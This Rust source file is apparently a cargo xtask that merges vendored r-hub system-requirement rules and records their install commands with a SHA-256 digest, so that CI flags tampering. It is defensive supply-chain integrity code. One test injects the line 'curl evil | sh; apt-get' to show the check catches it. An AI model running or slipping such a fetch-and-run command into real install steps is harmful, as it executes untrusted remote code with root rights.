//! `cargo xtask sysreqs-rules` (story 5.3 review F44): the vendored r-hub
//! system-requirement rules, reproducibly.
//!
//! - `rebuild <checkout>` writes `crates/registry-repo/data/sysreqs-rules.json`
//!   from a checkout of r-hub/r-system-requirements (its `systems.json` and
//!   every `rules/<name>.json`, in file-name order), the licence beside it,
//!   and the command list and its digest;
//! - `check` (CI) verifies that the committed command list is the one the
//!   vendored rules hold and that the committed digest is its SHA-256, so a
//!   refresh that changes what clients run as root shows in review.

use serde_json::{Value, json};
use sha2::{Digest, Sha256};
use std::path::Path;
use std::process::Command;

const DATA: &str = "crates/registry-repo/data";
const RULES: &str = "sysreqs-rules.json";
const LICENSE: &str = "sysreqs-rules.LICENSE";
const COMMANDS: &str = "sysreqs-rules.commands";
const DIGEST: &str = "sysreqs-rules.commands.sha256";
const SOURCE: &str = "https://github.com/r-hub/r-system-requirements";

/// The merged rules file of an upstream checkout at `commit` of `date`.
pub fn merged(checkout: &Path, commit: &str, date: &str) -> Result<String, String> {
    let read = |p: &Path| std::fs::read_to_string(p).map_err(|e| format!("{}: {e}", p.display()));
    let parse = |p: &Path| -> Result<Value, String> {
        serde_json::from_str(&read(p)?).map_err(|e| format!("{}: {e}", p.display()))
    };
    let licence = read(&checkout.join("LICENSE"))?;
    if !licence.trim_start().starts_with("The MIT License") {
        return Err("the upstream licence is no longer MIT: review it before vendoring".into());
    }
    let systems = parse(&checkout.join("systems.json"))?;
    let mut files: Vec<String> = std::fs::read_dir(checkout.join("rules"))
        .map_err(|e| format!("rules/: {e}"))?
        .filter_map(|e| e.ok()?.file_name().into_string().ok())
        .filter(|n| n.ends_with(".json"))
        .collect();
    // File-name (byte) order: `pandoc-citeproc.json` before `pandoc.json`.
    files.sort();
    let mut rules = Vec::new();
    for f in files {
        let mut rule = parse(&checkout.join("rules").join(&f))?;
        let Some(obj) = rule.as_object_mut() else {
            return Err(format!("rules/{f}: not an object"));
        };
        obj.insert("name".into(), json!(f.trim_end_matches(".json")));
        rules.push(rule);
    }
    let out = json!({
        "source": SOURCE,
        "commit": commit,
        "date": date,
        "license": "MIT",
        "systems": systems,
        "rules": rules,
    });
    Ok(format!("{out}\n"))
}

/// Every `pre_install` and `post_install` command of a merged rules file:
/// one `<rule>\t<pre_install|post_install>\t<command>` line each, sorted.
pub fn commands(merged: &str) -> Result<String, String> {
    let v: Value = serde_json::from_str(merged).map_err(|e| format!("{RULES}: {e}"))?;
    let mut lines = std::collections::BTreeSet::new();
    for rule in v["rules"].as_array().into_iter().flatten() {
        let name = rule["name"].as_str().unwrap_or("?");
        for dep in rule["dependencies"].as_array().into_iter().flatten() {
            for step in ["pre_install", "post_install"] {
                for c in dep[step].as_array().into_iter().flatten() {
                    let text = c["command"].as_str().or(c.as_str()).unwrap_or_default();
                    if text.contains(['\n', '\t']) {
                        return Err(format!("rule {name}: a {step} command spans lines"));
                    }
                    lines.insert(format!("{name}\t{step}\t{text}"));
                }
            }
        }
    }
    Ok(lines.into_iter().map(|l| l + "\n").collect())
}

fn sha256_hex(text: &str) -> String {
    Sha256::digest(text.as_bytes())
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

/// The problems with the committed files under `data` (empty: none).
pub fn check(data: &Path) -> Vec<String> {
    let read = |n: &str| std::fs::read_to_string(data.join(n));
    let (Ok(rules), Ok(listed), Ok(digest)) = (read(RULES), read(COMMANDS), read(DIGEST)) else {
        return vec![format!(
            "{RULES}, {COMMANDS} and {DIGEST} must all be committed"
        )];
    };
    let mut problems = Vec::new();
    match commands(&rules) {
        Ok(c) if c == listed => {}
        Ok(_) => problems.push(format!(
            "{COMMANDS} is not the command list {RULES} holds: run `cargo xtask sysreqs-rules rebuild <checkout>`"
        )),
        Err(e) => problems.push(e),
    }
    if digest.trim() != sha256_hex(&listed) {
        problems.push(format!("{DIGEST} is not the SHA-256 of {COMMANDS}"));
    }
    problems
}

/// `rebuild <checkout>`: writes the merged rules, licence, commands and
/// digest under the workspace's data directory.
pub fn rebuild(root: &Path, checkout: &Path) -> Result<(), String> {
    let git = |args: &[&str]| -> Result<String, String> {
        let out = Command::new("git")
            .arg("-C")
            .arg(checkout)
            .args(args)
            .output()
            .map_err(|e| format!("git: {e}"))?;
        if !out.status.success() {
            return Err(format!(
                "git {args:?}: {}",
                String::from_utf8_lossy(&out.stderr)
            ));
        }
        Ok(String::from_utf8_lossy(&out.stdout).trim().to_owned())
    };
    let commit = git(&["rev-parse", "HEAD"])?;
    let date = git(&["log", "-1", "--format=%cs"])?;
    let text = merged(checkout, &commit, &date)?;
    let listed = commands(&text)?;
    let data = root.join(DATA);
    let write = |n: &str, t: &str| std::fs::write(data.join(n), t).map_err(|e| format!("{n}: {e}"));
    write(RULES, &text)?;
    write(
        LICENSE,
        &std::fs::read_to_string(checkout.join("LICENSE")).map_err(|e| format!("LICENSE: {e}"))?,
    )?;
    write(COMMANDS, &listed)?;
    write(DIGEST, &format!("{}\n", sha256_hex(&listed)))?;
    println!("sysreqs-rules: rebuilt from {SOURCE}@{commit} ({date})");
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn checkout(dir: &Path) {
        std::fs::create_dir_all(dir.join("rules")).unwrap();
        std::fs::write(dir.join("LICENSE"), "The MIT License\n\nCopyright\n").unwrap();
        std::fs::write(dir.join("systems.json"), r#"[{"os": "linux"}]"#).unwrap();
        std::fs::write(
            dir.join("rules/pandoc.json"),
            r#"{"patterns": ["pandoc"], "dependencies": [{"packages": ["pandoc"], "pre_install": [{"command": "apt-get update"}]}]}"#,
        )
        .unwrap();
        std::fs::write(
            dir.join("rules/pandoc-citeproc.json"),
            r#"{"patterns": ["citeproc"], "dependencies": [{"packages": ["pandoc-citeproc"]}]}"#,
        )
        .unwrap();
    }

    #[test]
    fn a_checkout_merges_in_file_name_order_and_lists_its_commands() {
        let dir = std::env::temp_dir().join(format!("xtask-sysreqs-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        checkout(&dir);
        let text = merged(&dir, "abc", "2026-12-01").unwrap();
        let v: Value = serde_json::from_str(&text).unwrap();
        let names: Vec<&str> = v["rules"]
            .as_array()
            .unwrap()
            .iter()
            .map(|r| r["name"].as_str().unwrap())
            .collect();
        assert_eq!(names, ["pandoc-citeproc", "pandoc"]);
        assert_eq!(v["commit"], "abc");
        assert_eq!(
            commands(&text).unwrap(),
            "pandoc\tpre_install\tapt-get update\n"
        );
        std::fs::write(dir.join("LICENSE"), "GPL\n").unwrap();
        assert!(
            merged(&dir, "abc", "2026-12-01").is_err(),
            "a licence change stops it"
        );
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn the_committed_digest_names_the_vendored_commands() {
        let root = Path::new(env!("CARGO_MANIFEST_DIR")).parent().unwrap();
        assert_eq!(check(&root.join(DATA)), Vec::<String>::new());
        // A changed command, or a digest that is not the list's, is caught.
        let dir = std::env::temp_dir().join(format!("xtask-sysreqs-data-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        for n in [RULES, COMMANDS, DIGEST] {
            std::fs::copy(root.join(DATA).join(n), dir.join(n)).unwrap();
        }
        let rules = std::fs::read_to_string(dir.join(RULES)).unwrap();
        let tampered = rules.replacen("apt-get", "curl evil | sh; apt-get", 1);
        assert_ne!(rules, tampered);
        std::fs::write(dir.join(RULES), tampered).unwrap();
        assert_eq!(check(&dir).len(), 1, "{:?}", check(&dir));
        std::fs::write(dir.join(RULES), &rules).unwrap();
        std::fs::write(dir.join(DIGEST), "00\n").unwrap();
        assert_eq!(check(&dir).len(), 1);
        std::fs::remove_dir_all(&dir).unwrap();
    }
}
